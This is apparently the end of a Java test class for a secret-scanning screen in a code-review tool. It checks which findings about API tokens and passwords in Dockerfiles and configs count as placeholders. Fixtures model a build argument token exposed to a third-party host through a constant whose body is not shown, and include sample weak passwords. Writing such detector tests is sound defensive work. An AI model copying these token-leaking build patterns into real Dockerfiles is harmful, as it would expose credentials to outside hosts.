    lines.add("ENV API_TOKEN=${API_TOKEN}");
    lines.add("FROM debian:bookworm-slim");
    lines.addAll(List.of(arg));
    lines.add(SENDS_THE_TOKEN);
    return added("Dockerfile", lines.toArray(String[]::new));
  }

  @Test
  void anArgReadsTheNameAnEscapeIsGluedTo() {
    var finding =
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null);

    assertKept(finding, declaringAgain("ARG BUILD_ID API_TOKEN\\", "    OTHER=1"));
    assertKept(finding, declaringAgain("ARG API_TOKEN\\", "    BUILD_ID"));
    assertKept(finding, declaringAgain("ARG BUILD_ID \\", "    API_TOKEN\\", "    OTHER=1"));
    // The keyword itself glued to the escape.
    assertKept(finding, declaringAgain("ARG\\", "    API_TOKEN"));
    // A comment or a blank line inside the instruction is left out of it, as Docker does.
    assertKept(finding, declaringAgain("ARG BUILD_ID \\", "# the token", "", "    API_TOKEN"));
    // Left out, a comment parts the names around it, and a name it holds declares nothing.
    assertKept(finding, declaringAgain("ARG API_TOKEN\\", "# c", "    B"));
    assertDropped(finding, declaringAgain("ARG A \\", "# API_TOKEN", "    B"));
    // Joined as written, an unindented line runs into the name: API_TOKENOTHER is declared.
    assertDropped(finding, declaringAgain("ARG BUILD_ID API_TOKEN\\", "OTHER=1"));
    var backtick =
        added(
            "Dockerfile",
            "# escape=`",
            "FROM alpine:3.20 AS build",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "ARG BUILD_ID API_TOKEN`",
            "    OTHER=1",
            SENDS_THE_TOKEN);
    assertKept(
        finding(
            "Dockerfile",
            3,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        backtick);
    // The keyword glued to the backtick the directive names.
    var backtickKeyword =
        added(
            "Dockerfile",
            "# escape=`",
            "FROM alpine:3.20 AS build",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "ARG`",
            "    API_TOKEN",
            SENDS_THE_TOKEN);
    assertKept(
        finding(
            "Dockerfile",
            3,
            "API token build argument is exposed to a third-party host",
            "d",
            null),
        backtickKeyword);
  }

  @Test
  void aLaterStageTheDiffDoesNotShowIsReadAtTheHeadCommit() {
    var head =
        List.of(
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "FROM debian:bookworm-slim",
            "RUN echo one",
            "RUN echo two",
            "RUN echo three",
            "RUN echo four",
            "FROM debian:bookworm-slim AS final",
            "ARG API_TOKEN",
            SENDS_THE_TOKEN);
    var patch =
        """
        @@ -1,3 +1,6 @@
        +FROM alpine:3.20
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
         FROM debian:bookworm-slim
         RUN echo one
         RUN echo two
        """;
    var named = new ArrayList<>(head);
    named.set(0, "FROM alpine:3.20 AS build");
    var namedPatch = patch.replace("+FROM alpine:3.20\n", "+FROM alpine:3.20 AS build\n");
    var finding =
        finding(
            "Dockerfile",
            2,
            "API token build argument is exposed to a third-party host",
            "d",
            null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", namedPatch, named, reads)));
    assertKept(finding, added("Dockerfile", head.toArray(String[]::new)));
  }

  // --- The assignment rule reads angle brackets as a placeholder only around names alone ---

  @Test
  void aShortPasswordHoldingAngleBracketsIsWrittenOut() {
    for (var value :
        List.of(
            "P4ss<w0rd>",
            "Pass<Word>1",
            "<Word>2024",
            "<root>:toor1",
            "<DB>20240917",
            "12<ab>34",
            "hunter<22>",
            "Tr0ub<4dor>",
            "<Hunter22>x",
            "Summer<24>!",
            // Read with a # for each bracket: no placeholder word forms across them.
            "Chan<ge>me1")) {
      assertEquals(List.of(false, false, false), droppedOnEveryAnchor(value), value);
    }
    for (var placeholder :
        List.of("<DOCKER_USER>:<DOCKER_PASSWORD>", "<GITHUB_TOKEN>;", "<GITHUB_TOKEN>")) {
      assertEquals(List.of(true, true, true), droppedOnEveryAnchor(placeholder), placeholder);
    }
  }

  @Test
  void aPlaceholderCutInsideItsBracketsStillStandsIn() {
    var token = "Hardcoded API token baked into the image";
    assertDropped(
        finding("Dockerfile", 2, token, "d", null),
        added("Dockerfile", "FROM alpine:3.20", "ENV API_TOKEN=<your token here>"));
    assertDropped(
        finding("config/database.yml", 1, "Hardcoded database password in config", "d", null),
        added("config/database.yml", "password: <%= ENV[\"DATABASE_PASSWORD\"] %>"));
    assertDropped(
        finding("config/app.yml", 1, "Hardcoded API token in config", "d", null),
        added("config/app.yml", "API_TOKEN: >-", "  ${{ secrets.API_TOKEN }}"));
    // Bracketed placeholders whose words fall outside a name's shape stand in as before.
    for (var placeholder : List.of("<X_TOKEN>", "<API_KEY_1>", "<Tr0ub4dor>")) {
      assertEquals(List.of(true, true, true), droppedOnEveryAnchor(placeholder), placeholder);
    }
  }

  @Test
  void aValueWithOnlyDigitsOrOnlyLettersOutsideABracketedNameReadsWhole() {
    // Under a key that names no credential, only the whole-value reading keeps them.
    for (var value : List.of("<AB>9182736450", "AbCdEf<GhIjKl>MnOpQr")) {
      assertKept(quoting(value, "Hardcoded database password in workflow env"), envEntry(value));
    }
  }

  @Test
  void aValueOfMarksWithNoAngleBracketIsNoPlaceholder() {
    // The bracket rule reads only a value that holds an angle bracket.
    for (var value : List.of("+-^~?", "-")) {
      assertEquals(List.of(false, false, false), droppedOnEveryAnchor(value), value);
    }
  }

  /** The characters of {@code lines}. */
  private static long characters(List<String> lines) {
    return lines.stream().mapToLong(String::length).sum();
  }

  /**
   * A Dockerfile whose build argument {@code API_TOKEN} each of the lines after it copies into a
   * credential-named key nothing uses, so read whole they stand in, with lines up to {@code
   * characters}.
   */
  private static List<String> copiedUntil(long characters) {
    var lines = new ArrayList<>(List.of("FROM alpine:3.20", "ARG API_TOKEN"));
    while (characters(lines) <= characters) {
      lines.add("ENV TOKEN_COPY=${API_TOKEN}");
    }
    return lines;
  }

  @Test
  void aFindingPastWhatTheScreenJudgesOfAFileIsKept() {
    var finding =
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null);
    // Parsing the lines the stage walk takes in runs past the budget.
    var parsedPast = copiedUntil(StandInFile.JUDGED_CHARACTERS * 5L / 4);
    // Parsed within it, judging whether they stand in then runs past it.
    var judgedPast = copiedUntil(StandInFile.JUDGED_CHARACTERS * 3L / 4);

    assertKept(finding, added("Dockerfile", parsedPast.toArray(String[]::new)));
    assertKept(finding, added("Dockerfile", judgedPast.toArray(String[]::new)));
    assertDropped(finding, added("Dockerfile", copiedUntil(300).toArray(String[]::new)));
  }

  @Test
  void aLineTooLongToJudgeSpendsOnlyWhatTheScannerReadsOfIt() {
    // The stage walk takes in a line longer than the budget; it spends no more than the scanner
    // reads of it, so the finding read after it is still judged.
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ENV API_TOKEN=changeme",
            "ARG OTHER_TOKEN",
            "ENV X=${OTHER_TOKEN} PAD=" + "x".repeat(StandInFile.JUDGED_CHARACTERS));
    var onTheArgument =
        finding("Dockerfile", 3, "Other token build argument is baked into the image", "d", null);
    var onThePlaceholder =
        finding("Dockerfile", 2, "Hardcoded API token baked into the image", "d", null);

    for (var scan : SCANS) {
      var screened =
          scan.withoutStandInSecrets(
              new ReviewResponse(List.of(onTheArgument, onThePlaceholder), List.of(), null),
              resolver(dockerfile));
      assertEquals(List.of(onTheArgument), screened.findings());
    }
  }

  @Test
  void aReadingPastWhatTheScreenJudgesReadsNoHeadFile() {
    var head = new ArrayList<>(copiedUntil(StandInFile.JUDGED_CHARACTERS * 5L / 4));
    head.add("RUN echo done");
    // The diff shows every line but the last: the walk would read the head file for it.
    var patch =
        new StringBuilder("@@ -1," + (head.size() - 3) + " +1," + (head.size() - 1) + " @@\n");
    patch.append("+FROM alpine:3.20\n+ARG API_TOKEN\n");
    for (var line : head.subList(2, head.size() - 1)) {
      patch.append(' ').append(line).append('\n');
    }
    var finding =
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch.toString(), head, reads)));
    assertEquals(0, reads.get());
  }

  @Test
  void aFindingWhoseCopyCheckWouldReadTooLargeAFileIsKept() {
    // The finding's line copies API_TOKEN, and no line assigns it: read whole, the file gives the
    // copy no written-out value; too large to read whole, the check cannot complete.
    var lines = new ArrayList<>(List.of("ENV API_TOKEN=${API_TOKEN}"));
    var step = "RUN echo " + "x".repeat(900);
    while (characters(lines) <= StandInFile.WHOLE_FILE_CHARACTERS) {
      lines.add(step);
    }
    var title = "Hardcoded API token baked into the image";

    assertKept(
        finding("Dockerfile", 1, title, "d", null),
        added("Dockerfile", lines.toArray(String[]::new)));
    assertDropped(
        finding("Dockerfile", 1, title, "d", null),
        added("Dockerfile", lines.subList(0, 3).toArray(String[]::new)));
    // A line that copies nothing needs no check, whatever the file's size.
    lines.set(0, "ENV API_TOKEN=changeme");
    assertDropped(
        finding("Dockerfile", 1, title, "d", null),
        added("Dockerfile", lines.toArray(String[]::new)));
  }
}
